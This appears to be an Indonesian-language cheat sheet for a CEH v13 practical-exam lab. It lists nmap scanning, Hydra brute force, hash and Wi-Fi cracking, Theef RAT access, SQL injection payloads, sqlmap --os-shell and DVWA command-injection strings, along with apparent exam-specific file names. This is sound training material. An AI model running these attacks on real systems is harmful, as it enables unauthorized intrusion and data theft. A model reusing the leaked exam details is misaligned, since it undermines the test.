# CEH v13 AI Practical Exam Cheatsheet

> Subnet lab: `10.10.55.0/24` · Web: `192.168.44.0/24` · Mesin: **EH Workstation-1** (Parrot) & **EH Workstation-2** (Windows 11)
> Ganti `<TIP>` = Target IP, `<SUBNET>` = `10.10.55.0/24`

---

## 1. Network Scanning & Enumeration

### Host discovery
```bash
nmap -sn <SUBNET>                      # ping sweep, cari host hidup
nmap -sn <SUBNET> -oG - | grep Up      # output ringkas
netdiscover -r <SUBNET>                # ARP discovery
```

### Scan umum
```bash
nmap -A -T4 <TIP>                      # aggressive: OS, version, script, traceroute
nmap -sV -p- -T4 <TIP>                 # semua port + versi service
nmap -sC -sV -p <port> <TIP>           # default script di port tertentu
nmap -O <TIP>                          # deteksi OS
nmap --script vuln <TIP>               # vulnerability scan
```

### Cari host berdasarkan port (paling sering dipakai)
```bash
nmap -p <PORT> --open -T4 <SUBNET>
```

| Target yang dicari            | Port              | Catatan                                   |
|-------------------------------|-------------------|-------------------------------------------|
| Domain Controller             | 88, 389, 445, 3268| Lihat field `DNS_Computer_Name` / `FQDN` di output `-A` (script `rdp-ntlm-info` / `smb-os-discovery` / `ldap`) |
| RDP                           | 3389              | Windows remote desktop                    |
| SSH / Telnet                  | 22 / 23           | Linux remote login                        |
| SMB                           | 139, 445          | File share Windows                        |
| Android (ADB)                 | 5555              | Mobile device                             |
| RAT Theef                     | 9871, 6703        | Target RAT                                |
| Mercury IMAP (XAMPP/WAMP)     | 143               | Lihat versi di kolom VERSION `-sV`        |
| MariaDB / MySQL               | 3306 (bisa non-standar) | Wajib `-p-`, port bisa dipindah     |

### Enumerasi DC / domain
```bash
nmap -A -T4 -p 389,445,3389 <TIP>                        # ambil DNS_Computer_Name
nmap --script smb-os-discovery -p445 <TIP>
nmap --script rdp-ntlm-info -p3389 <TIP>
```

> **Tips:** service di port non-standar hanya ketemu kalau scan `-p-`. Jangan percaya default port.

---

## 2. Password Cracking / Brute Force (Online)

### Hydra – format umum
```bash
hydra -l <user> -P <wordlist> <proto>://<TIP> -f -V
hydra -L users.txt -P passwords.txt <proto>://<TIP> -f
```
`-f` = stop saat ketemu · `-V` = verbose · `-t 4` = thread (RDP sebaiknya kecil)

| Service | Perintah |
|---------|----------|
| RDP     | `hydra -l Jones -P passwords.txt rdp://<TIP> -f` |
| SSH     | `hydra -L users.txt -P passwords.txt ssh://<TIP> -f` |
| Telnet  | `hydra -L users.txt -P passwords.txt telnet://<TIP> -f` |
| SMB     | `hydra -L users.txt -P passwords.txt smb://<TIP> -f` |
| FTP     | `hydra -L users.txt -P passwords.txt ftp://<TIP> -f` |

> **Tips:** username bisa case-sensitive → coba `Jones` **dan** `jones`.
> Wordlist umum: `/usr/share/wordlists/rockyou.txt`, atau wordlist yang disediakan di Desktop/Documents.

### Alternatif SMB
```bash
nmap --script smb-brute -p445 <TIP>
crackmapexec smb <TIP> -u users.txt -p passwords.txt
```

---

## 3. Offline Hash Cracking

### Identifikasi hash
```bash
hash-identifier            # interaktif
hashid '<hash>'
```

| Panjang hex | Kemungkinan |
|-------------|-------------|
| 32          | MD5 / NTLM  |
| 40          | SHA1        |
| 56          | SHA224      |
| 64          | SHA256      |
| 128         | SHA512      |

### John / Hashcat
```bash
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
john --show hash.txt

hashcat -m 0    hash.txt rockyou.txt     # MD5
hashcat -m 100  hash.txt rockyou.txt     # SHA1
hashcat -m 1400 hash.txt rockyou.txt     # SHA256
hashcat -m 1000 hash.txt rockyou.txt     # NTLM
```
Alternatif cepat: **crackstation.net** / **hashes.com** (kalau ada akses internet).

---

## 4. Remote Access & Lateral Movement

### RDP
```bash
xfreerdp /u:<user> /p:'<pass>' /v:<TIP> +clipboard /cert:ignore
rdesktop <TIP>
```
Dari Windows: `mstsc` → masukkan IP.

### SSH / Telnet (Linux target)
```bash
ssh <user>@<TIP>
telnet <TIP>
# setelah masuk:
find / -name "StealthNet.txt" 2>/dev/null
cat /path/to/file
```

### SMB
```bash
smbclient -L //<TIP> -U <user>              # list share
smbclient //<TIP>/<share> -U <user>         # masuk share
smb: \> ls
smb: \> get QuantumCoder.txt
```
Dari Windows Explorer: `\\<TIP>\` → login user/pass.

### ADB (Android, port 5555)
```bash
adb connect <TIP>:5555
adb devices
adb shell                                    # shell interaktif
adb pull /sdcard/ ./sdcard_dump              # tarik semua isi sdcard
tree sdcard_dump | less                      # cari file (mis. .bmp)
find sdcard_dump -iname "*.bmp"
```

### RAT – Theef (Windows)
1. Cari target: `nmap -p 9871,6703 --open <SUBNET>`
2. Jalankan `Client210.exe` (folder Theef) → masukkan IP target → Connect.
3. File Manager → navigasi via GUI sampai folder user.
4. Kalau GUI tidak bisa lanjut, **ketik path manual** di address/search bar, mis. `C:\Users\Martin\...\Honeywell`.
5. Hitung jumlah file.

---

## 5. Steganography

| Jenis file / clue                         | Tool |
|-------------------------------------------|------|
| `.txt` dengan whitespace tersembunyi + key | **SNOW** |
| `.bmp`, `.png` (Windows GUI)              | **OpenStego**, **QuickStego** |
| `.jpg`, `.bmp`, `.wav` (Linux)            | **steghide** |
| Gambar apa pun – cek cepat                | `strings`, `exiftool`, `zsteg` (png/bmp), `binwalk` |

```bash
# SNOW (Windows: SNOW.EXE)
snow -C -p "password" pixelpioneer.txt

# steghide
steghide info image.bmp
steghide extract -sf image.bmp              # Enter kalau tanpa passphrase
steghide extract -sf image.bmp -p <pass>

# quick checks
strings image.bmp | tail
exiftool image.bmp
zsteg image.bmp
binwalk -e image.bmp
```

> **Clue "left open / unguarded"** = biasanya **tanpa password** (kosongkan passphrase).

---

## 6. Cryptography, Encoding & Encrypted Containers

### CryptoForge (`.cfe`)
Windows → klik kanan file `.cfe` → **Decrypt** → masukkan password (hint dari soal, mis. password hasil crack RDP).

### VeraCrypt
1. Crack hash password dulu (lihat §3).
2. Buka **VeraCrypt** → *Select File* → pilih volume (mis. `C:\Mass1nfo`).
3. Pilih drive letter kosong → **Mount** → masukkan password.
4. Buka drive di Explorer → baca file (mis. `CS_eng.txt`).
5. Selesai → **Dismount**.

### Base64
```bash
echo '<string>' | base64 -d
for f in *; do echo "== $f"; base64 -d "$f"; echo; done   # decode banyak file
```
Windows (PowerShell):
```powershell
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("<string>"))
```
Alternatif: **CyberChef** (From Base64).

### Hash file
```bash
sha1sum file;  sha224sum file;  sha256sum file;  md5sum file
```
```powershell
Get-FileHash file -Algorithm SHA1      # MD5, SHA256, SHA384, SHA512 (tanpa SHA224)
certutil -hashfile file SHA1
```
> SHA224 di Windows → pakai **DIE** atau **HashCalc** (lihat §7).

---

## 7. Malware Analysis (Static)

| Info yang dicari                     | Tool & lokasi |
|--------------------------------------|---------------|
| Image Version, Subsystem, Linker ver | **PE Explorer** → *Headers Info* / **CFF Explorer** → *Optional Header* (`MajorImageVersion.MinorImageVersion`) |
| Hash (MD5/SHA1/SHA224/SHA256), entropy | **Detect It Easy (DIE)** → centang *Advanced* → **File info** → pilih method (mis. SHA224) |
| Tipe file, packer, compiler          | **DIE**, `file <binary>` |
| Strings / IoC                        | `strings`, **BinText** |
| Import/Export                        | **PE Explorer**, **Dependency Walker** |
| ELF info (Linux)                     | `file`, `readelf -h`, `sha224sum` |

```bash
file Ghostware
sha224sum Ghostware | cut -c53-56     # 4 karakter terakhir dari 56
```

---

## 8. Network Traffic Analysis (Wireshark)

### Filter penting
| Tujuan                           | Filter |
|----------------------------------|--------|
| Traffic ke target DDoS           | `ip.dst == 172.22.10.10` |
| SYN flood                        | `tcp.flags.syn == 1 && tcp.flags.ack == 0` |
| Cari string di paket             | `frame contains "IoT Publish Message"` |
| MQTT (IoT)                       | `mqtt` · publish: `mqtt.msgtype == 3` |
| HTTP POST (kredensial)           | `http.request.method == "POST"` |
| Filter per host                  | `ip.addr == <IP>` |

### Menu yang sering dipakai
- **Statistics → Conversations / Endpoints (IPv4)** → lihat IP penyerang dengan jumlah paket terbanyak.
- **Statistics → Protocol Hierarchy** → protokol dominan.
- **Edit → Find Packet** (Ctrl+F) → *String* + *Packet details* → cari teks.
- **Follow → TCP Stream** → rekonstruksi percakapan.

### Identifikasi OS penyerang (Windows vs Linux)
Lihat **TTL** di IP header paket dari IP penyerang:

| TTL awal | OS |
|----------|----|
| ~128     | **Windows** |
| ~64      | Linux / Android |
| ~255     | Cisco / network device |

Filter cepat: `ip.ttl == 128 && ip.dst == 172.22.10.10` → lihat Source IP.

### MQTT topic
Paket `Publish Message` → expand **MQ Telemetry Transport Protocol** → field **Topic**.

---

## 9. Wireless Cracking

```bash
aircrack-ng Credmapwifi.cap                              # lihat BSSID/ESSID & handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt Credmapwifi.cap
aircrack-ng -b <BSSID> -w wordlist.txt Credmapwifi.cap   # kalau ada banyak AP
```
> Butuh WPA handshake di capture. Wordlist bisa disediakan di lab.

---

## 10. Web Application Hacking

### Recon cepat
```bash
whatweb http://<host>
nikto -h http://<host>
gobuster dir -u http://<host> -w /usr/share/wordlists/dirb/common.txt -x txt,php
dirb http://<host>
```
> Coba akses langsung file yang disebut di soal: `http://training.cehorg.com/phantom.txt`

### Parameter tampering / IDOR
Ubah nilai parameter di URL langsung:
```
http://www.cehorg.com/index.php?page_id=103
```
Coba juga lewat Burp (Repeater) kalau parameter ada di POST/cookie.

### SQL Injection – manual
```
' OR 1=1 --
admin' --
' UNION SELECT 1,2,3 --
```

### SQL Injection – sqlmap (dengan login)
1. Login (mis. `Sarah/abc123`), ambil **cookie** dari DevTools (F12 → Application/Storage → Cookies) atau `document.cookie` di Console.
2. Cari URL dengan parameter (mis. `viewprofile.aspx?id=1`).

```bash
sqlmap -u "http://<host>/page?id=1" --cookie="<cookie>" --dbs
sqlmap -u "http://<host>/page?id=1" --cookie="<cookie>" -D <db> --tables
sqlmap -u "http://<host>/page?id=1" --cookie="<cookie>" -D <db> -T <table> --columns
sqlmap -u "http://<host>/page?id=1" --cookie="<cookie>" -D <db> -T <table> --dump
sqlmap -u "http://<host>/page?id=1" --cookie="<cookie>" --os-shell
```
Flag berguna: `--batch` (auto yes), `--level=5 --risk=3`, `--forms`, `--crawl=2`.

> Cari kolom spesifik (mis. `cybersec`):
> `sqlmap ... --search -C cybersec`

### DVWA – Command Injection (Windows host)
Login `admin/password` → set **DVWA Security = Low** → menu **Command Injection**:
```
127.0.0.1 | dir C:\wamp64\www\DVWA\SecureWeb\prod\
127.0.0.1 | type C:\wamp64\www\DVWA\SecureWeb\prod\<file>
```
Lalu decode isi file (base64) → lihat §6.

| Linux target          | Windows target |
|-----------------------|----------------|
| `; ls -la /path`      | `\| dir C:\path` |
| `; cat file`          | `\| type file` |
| `; whoami`            | `\| whoami` |

---

## 11. Alur Kerja Cepat (Checklist)

1. `nmap -sn <SUBNET>` → daftar host.
2. `nmap -sV -p- -T4` per host (atau `-A`) → catat port & service tiap IP.
3. Petakan: port 3389/22/23/445/5555/9871 → host mana.
4. Brute force service yang dibutuhkan (Hydra).
5. Masuk, ambil file, lalu decrypt / stego / hash sesuai jenis file.
6. File lokal di workstation → Wireshark / DIE / PE Explorer / VeraCrypt / aircrack.
7. Web → recon, parameter tampering, SQLi (sqlmap + cookie), DVWA command injection.

> **Selalu cek format jawaban** (jumlah karakter, huruf besar/kecil, posisi simbol) sebelum submit.
